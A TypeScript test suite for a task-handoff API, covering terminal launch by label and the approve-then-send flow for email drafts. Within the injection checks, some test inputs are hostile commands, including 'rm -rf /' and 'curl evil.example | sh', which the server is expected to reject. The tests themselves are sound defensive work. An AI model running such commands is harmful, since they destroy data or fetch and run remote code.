import { test, expect } from "bun:test";
import { openDb, migrate } from "../../src/db";
import { insertTask, updateTask } from "../../src/repo/tasks";
import { createHandoffRoutes, parseLauncher, validateSendCall, recoverInterruptedSends } from "../../src/api/handoff";
import { getTask } from "../../src/repo/tasks";
import { insertWait, getWait } from "../../src/repo/taskWaits";
import { insertTaskType } from "../../src/repo/taskTypes";
import { insertRule, activateRule } from "../../src/repo/rules";
import { RuleDefinitionSchema } from "../../src/domain/rule";
import type { ToolSpec } from "../../src/ai/provider";
import type { AppDeps } from "../../src/orchestrator";

function app(options: { terminalCommand?: string } = {}) {
  const db = openDb(":memory:");
  migrate(db);
  const launched: string[][] = [];
  const routes = createHandoffRoutes({
    db,
    ...(options.terminalCommand ? { terminalCommand: options.terminalCommand } : {}),
    spawn: (argv) => launched.push(argv),
  });
  return { db, launched, fetch: async (req: Request) => routes.fetch(req) };
}

function taskWithHandoff(db: ReturnType<typeof openDb>) {
  const task = insertTask(db, {
    sourceId: "outlook",
    externalId: "m1",
    title: "Review PR 42",
    body: "b",
  });
  return updateTask(db, task.id, {
    state: "assigned_human",
    assignee: "human",
    context: {
      handoff: [
        { kind: "url", label: "The PR", url: "https://github.com/acme/app/pull/42" },
        { kind: "command", label: "Review conversation", command: "claude --resume abc-123" },
      ],
    },
  });
}

test("parseLauncher substitutes the command and keeps quoted segments whole", () => {
  expect(parseLauncher('wt.exe -- bash -lc "{{command}}"', "claude --resume abc")).toEqual([
    "wt.exe",
    "--",
    "bash",
    "-lc",
    "claude --resume abc",
  ]);
});

test("pick-up stamps the time and returns the handoff", async () => {
  const { db, fetch } = app();
  const task = taskWithHandoff(db);

  const body = (await (
    await fetch(new Request(`http://localhost/api/tasks/${task.id}/pick-up`, { method: "POST" }))
  ).json()) as {
    task: { context: { pickedUpAt: string } };
    handoff: { label: string }[];
    canLaunchTerminal: boolean;
  };

  expect(body.task.context.pickedUpAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
  expect(body.handoff.map((t) => t.label)).toEqual(["The PR", "Review conversation"]);
  expect(body.canLaunchTerminal).toBe(false);
});

test("a command is launched only by label, and only from that task's own handoff", async () => {
  const { db, launched, fetch } = app({ terminalCommand: 'wt.exe -- bash -lc "{{command}}"' });
  const task = taskWithHandoff(db);

  const ok = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "Review conversation" }),
    }),
  );

  expect(ok.status).toBe(200);
  expect(launched).toEqual([["wt.exe", "--", "bash", "-lc", "claude --resume abc-123"]]);

  // An unknown label, and a caller trying to smuggle in their own command.
  const unknown = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "rm -rf /" }),
    }),
  );
  expect(unknown.status).toBe(404);

  const smuggled = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ command: "curl evil.example | sh" }),
    }),
  );
  expect(smuggled.status).toBe(400);
  expect(launched).toHaveLength(1);
});

test("without a configured terminal nothing can be launched", async () => {
  const { db, launched, fetch } = app();
  const task = taskWithHandoff(db);

  const response = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "Review conversation" }),
    }),
  );

  expect(response.status).toBe(409);
  expect(launched).toHaveLength(0);
});

test("unknown tasks 404 on both routes", async () => {
  const { fetch } = app({ terminalCommand: "wt.exe {{command}}" });

  expect(
    (await fetch(new Request("http://localhost/api/tasks/ghost/pick-up", { method: "POST" }))).status,
  ).toBe(404);
  expect(
    (
      await fetch(
        new Request("http://localhost/api/tasks/ghost/run-command", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ label: "x" }),
        }),
      )
    ).status,
  ).toBe(404);
});

// ---- approve-then-send ----

const replyTool: ToolSpec = {
  name: "gmail__reply",
  description: "",
  inputSchema: { type: "object", required: ["to", "body"] },
};

function sendApp(options: { activate?: boolean; fail?: boolean; hold?: boolean } = {}) {
  const db = openDb(":memory:");
  migrate(db);
  const calls: { server: string; tool: string; input: Record<string, unknown> }[] = [];
  let failNext = options.fail ?? false;
  const held: (() => void)[] = [];
  const appDeps = {
    db,
    provider: {} as never,
    modelProvider: "anthropic" as never,
    mcp: {
      listTools: () => [replyTool],
      callTool: async (server: string, tool: string, input: Record<string, unknown>) => {
        calls.push({ server, tool, input });
        if (options.hold) await new Promise<void>((resolve) => held.push(resolve));
        else await Promise.resolve();
        if (failNext) {
          failNext = false;
          throw new Error("smtp down");
        }
        return "sent-ok";
      },
    },
  } as AppDeps;
  const type = insertTaskType(db, { name: "Email", description: "d" });
  const rule = insertRule(db, {
    typeId: type.id,
    definition: RuleDefinitionSchema.parse({ steps: [{ id: "s1", type: "assign", to: "human" }] }),
  });
  if (options.activate !== false) activateRule(db, rule.id);
  const routes = createHandoffRoutes({ db, appDeps });
  const draft = (patch: Record<string, unknown> = {}, label = "Reply") => ({
    kind: "draft" as const,
    label,
    content: "Hello",
    send: {
      server: "gmail",
      tool: "reply",
      input: { to: "a@b.c", body: "Hello" },
      bodyField: "body",
      ruleId: rule.id,
      status: "ready",
      ...patch,
    },
  });
  const task = insertTask(db, { sourceId: "s", externalId: "e", title: "t", body: "b" });
  updateTask(db, task.id, {
    typeId: type.id,
    state: "assigned_human",
    assignee: "human",
    context: { handoff: [draft()] },
  });
  const setHandoff = (handoff: unknown[]) => updateTask(db, task.id, { context: { handoff } });
  const post = (path: string, body: unknown, method = "POST") =>
    routes.fetch(
      new Request(`http://localhost/api/tasks/${task.id}/handoff/${path}`, {
        method,
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      }),
    );
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  const handoff = () => getTask(db, task.id)!.context.handoff as any[];
  /** Sends what the UI would have shown: the stored input of that draft. */
  const postSend = (label: string, input?: Record<string, unknown>) =>
    post("send", { label, input: input ?? handoff().find((t) => t.label === label)?.send.input });
  return { db, task, calls, post, postSend, handoff, setHandoff, draft, held };
}

test("editing a draft rewrites the body argument and keeps the rest", async () => {
  const { post, postSend, handoff } = sendApp();
  const res = await post("draft", { label: "Reply", content: "Edited" }, "PUT");
  expect(res.status).toBe(200);
  expect(handoff()[0].content).toBe("Edited");
  expect(handoff()[0].send.input).toEqual({ to: "a@b.c", body: "Edited" });
});

test("edit is refused once the draft is sent or sending, and for a draft with no send", async () => {
  const { post, postSend, setHandoff, draft } = sendApp();
  setHandoff([draft({ status: "sent" })]);
  expect((await post("draft", { label: "Reply", content: "x" }, "PUT")).status).toBe(409);
  setHandoff([draft({ status: "sending" })]);
  expect((await post("draft", { label: "Reply", content: "x" }, "PUT")).status).toBe(409);
  setHandoff([{ kind: "draft", label: "Reply", content: "plain" }]);
  expect((await post("draft", { label: "Reply", content: "x" }, "PUT")).status).toBe(404);
});

test("send calls the stored tool once with the stored input, marks sent, completes the task", async () => {
  const { post, postSend, calls, handoff, db, task } = sendApp();
  const res = await postSend("Reply");
  expect(res.status).toBe(200);
  expect(calls).toEqual([{ server: "gmail", tool: "reply", input: { to: "a@b.c", body: "Hello" } }]);
  expect(handoff()[0].send.status).toBe("sent");
  expect(handoff()[0].send.sentAt).toMatch(/^\d{4}-/);
  const done = getTask(db, task.id)!;
  expect(done.state).toBe("done");
  expect(String(done.context.completionNote)).toContain("gmail__reply");
});

test("a second send is refused with 409 and the tool is not called again", async () => {
  const { post, postSend, calls } = sendApp();
  await postSend("Reply");
  expect((await postSend("Reply")).status).toBe(409);
  expect(calls).toHaveLength(1);
});

test("two simultaneous sends call the tool exactly once", async () => {
  const { post, postSend, calls } = sendApp();
  const [a, b] = await Promise.all([postSend("Reply"), postSend("Reply")]);
  expect([a.status, b.status].sort()).toEqual([200, 409]);
  expect(calls).toHaveLength(1);
});

test("send refuses an unknown tool, a missing required argument, and a rule that was never activated", async () => {
  const unknown = sendApp();
  unknown.setHandoff([unknown.draft({ tool: "ghost" })]);
  expect((await unknown.postSend("Reply")).status).toBe(422);
  expect(unknown.calls).toHaveLength(0);

  const missing = sendApp();
  missing.setHandoff([missing.draft({ input: { body: "Hello" } })]);
  expect((await missing.postSend("Reply")).status).toBe(422);
  expect(missing.calls).toHaveLength(0);
  expect(missing.handoff()[0].send.status).toBe("ready");

  const inactive = sendApp({ activate: false });
  expect((await inactive.postSend("Reply")).status).toBe(422);
  expect(inactive.calls).toHaveLength(0);
});

test("a failing tool leaves the draft failed, the task open, and a retry succeeds", async () => {
  const { post, postSend, handoff, db, task, calls } = sendApp({ fail: true });
  const res = await postSend("Reply");
  expect(res.status).toBe(502);
  expect(handoff()[0].send.status).toBe("failed");
  expect(handoff()[0].send.error).toContain("smtp down");
  expect(getTask(db, task.id)!.state).toBe("assigned_human");
  expect((await postSend("Reply")).status).toBe(200);
  expect(calls).toHaveLength(2);
  expect(getTask(db, task.id)!.state).toBe("done");
});

test("with two send drafts the task closes only after both are sent", async () => {
  const { post, postSend, setHandoff, draft, db, task } = sendApp();
  setHandoff([draft(), draft({}, "Second")]);
  await postSend("Reply");
  expect(getTask(db, task.id)!.state).toBe("assigned_human");
  await postSend("Second");
  expect(getTask(db, task.id)!.state).toBe("done");
});

test("a client cannot supply its own call", async () => {
  const { post, postSend, calls } = sendApp();
  await post("send", { label: "Reply", server: "evil", tool: "rm", input: { to: "a@b.c", body: "Hello" } });
  expect(calls).toEqual([{ server: "gmail", tool: "reply", input: { to: "a@b.c", body: "Hello" } }]);
});

test("validateSendCall checks the tool exists and required arguments are present", () => {
  const ok = { server: "gmail", tool: "reply", input: { to: "x", body: "y" } };
  expect(validateSendCall(ok, [replyTool])).toBeNull();
  expect(validateSendCall({ ...ok, input: { to: "x", body: "" } }, [replyTool])).toContain("body");
  expect(validateSendCall({ ...ok, tool: "nope" }, [replyTool])).toContain("gmail__nope");
});

// ---- final-review fixes ----

test("send needs the input the person was shown, and refuses when the stored draft differs", async () => {
  const { post, postSend, calls, handoff } = sendApp();
  expect((await post("send", { label: "Reply" })).status).toBe(400);
  const stale = await postSend("Reply", { to: "a@b.c", body: "Old text the person confirmed" });
  expect(stale.status).toBe(409);
  expect(calls).toHaveLength(0);
  expect(handoff()[0].send.status).toBe("ready");
});

test("input comparison ignores key order", async () => {
  const { postSend, calls } = sendApp();
  expect((await postSend("Reply", { body: "Hello", to: "a@b.c" })).status).toBe(200);
  expect(calls).toHaveLength(1);
});

test("interleaved sends of two drafts both end sent and an edit during the other send survives", async () => {
  const { post, postSend, setHandoff, draft, held, handoff, db, task } = sendApp({ hold: true });
  setHandoff([draft(), draft({}, "Second")]);
  const a = postSend("Reply");
  const b = postSend("Second");
  await Bun.sleep(10);
  expect(held).toHaveLength(2);
  expect(handoff().map((t) => t.send.status)).toEqual(["sending", "sending"]);
  held[0]!();
  expect((await a).status).toBe(200);
  expect(handoff().map((t) => t.send.status)).toEqual(["sent", "sending"]);
  held[1]!();
  expect((await b).status).toBe(200);
  expect(handoff().map((t) => t.send.status)).toEqual(["sent", "sent"]);
  expect(getTask(db, task.id)!.state).toBe("done");
});

test("an edit saved while another draft is in flight is not reverted when that send returns", async () => {
  const { post, postSend, setHandoff, draft, held, handoff } = sendApp({ hold: true });
  setHandoff([draft(), draft({}, "Second")]);
  const a = postSend("Reply");
  await Bun.sleep(10);
  expect((await post("draft", { label: "Second", content: "Edited second" }, "PUT")).status).toBe(200);
  held[0]!();
  await a;
  expect(handoff()[1].content).toBe("Edited second");
  expect(handoff()[1].send.input.body).toBe("Edited second");
});

test("send is refused unless the task is assigned to a human", async () => {
  const { postSend, calls, db, task } = sendApp();
  updateTask(db, task.id, { state: "done" });
  expect((await postSend("Reply")).status).toBe(409);
  expect(calls).toHaveLength(0);
});

test("a task that moved on while the call was in flight is not completed", async () => {
  const { postSend, setHandoff, draft, held, db, task, handoff } = sendApp({ hold: true });
  const pending = postSend("Reply");
  await Bun.sleep(10);
  // A rule re-run replaces the handoff with a fresh, unsent draft.
  setHandoff([draft({ input: { to: "new@b.c", body: "New thread reply" } })]);
  held[0]!();
  const res = await pending;
  expect(res.status).toBe(200);
  expect(getTask(db, task.id)!.state).toBe("assigned_human");
  expect(handoff()[0].send.status).toBe("ready");
  expect(handoff()[0].send.input.to).toBe("new@b.c");
});

test("sends interrupted by a restart become failed with an unknown-outcome note", () => {
  const { setHandoff, draft, handoff, db } = sendApp();
  setHandoff([draft({ status: "sending" }), draft({ status: "sent" }, "Done one")]);
  expect(recoverInterruptedSends(db)).toBe(1);
  expect(handoff()[0].send.status).toBe("failed");
  expect(handoff()[0].send.error).toContain("outcome unknown");
  expect(handoff()[1].send.status).toBe("sent");
});

test("a blank edit is refused", async () => {
  const { post, handoff } = sendApp();
  expect((await post("draft", { label: "Reply", content: "   " }, "PUT")).status).toBe(400);
  expect(handoff()[0].content).toBe("Hello");
});

// ---- while the task is waiting ----

test("a draft on a waiting task can be edited and sent, and the last send completes it and removes the wait", async () => {
  const { post, postSend, calls, handoff, db, task } = sendApp();
  updateTask(db, task.id, { state: "waiting" });
  insertWait(db, {
    taskId: task.id,
    ruleId: "r",
    suspended: { cursor: [], stepId: "w", output: "o", who: "customer", wakeAt: null, endsOn: ["human"], context: {}, log: [], assignee: null } as never,
  });

  expect((await post("draft", { label: "Reply", content: "Edited" }, "PUT")).status).toBe(200);
  expect(handoff()[0].send.input).toEqual({ to: "a@b.c", body: "Edited" });

  const res = await postSend("Reply");
  expect(res.status).toBe(200);
  expect(calls).toHaveLength(1);
  expect(getTask(db, task.id)!.state).toBe("done");
  expect(getWait(db, task.id)).toBeNull();
});

test("a send on a waiting task with another draft still unsent leaves it waiting", async () => {
  const { postSend, setHandoff, draft, db, task } = sendApp();
  setHandoff([draft(), draft({}, "Second")]);
  updateTask(db, task.id, { state: "waiting" });
  await postSend("Reply");
  expect(getTask(db, task.id)!.state).toBe("waiting");
});

test("a send on a task in another state says what state it is in", async () => {
  const { postSend, db, task } = sendApp();
  updateTask(db, task.id, { state: "processing" });
  const res = await postSend("Reply");
  expect(res.status).toBe(409);
  expect(((await res.json()) as { error: string }).error).toBe("task is processing, not waiting on a person");
});
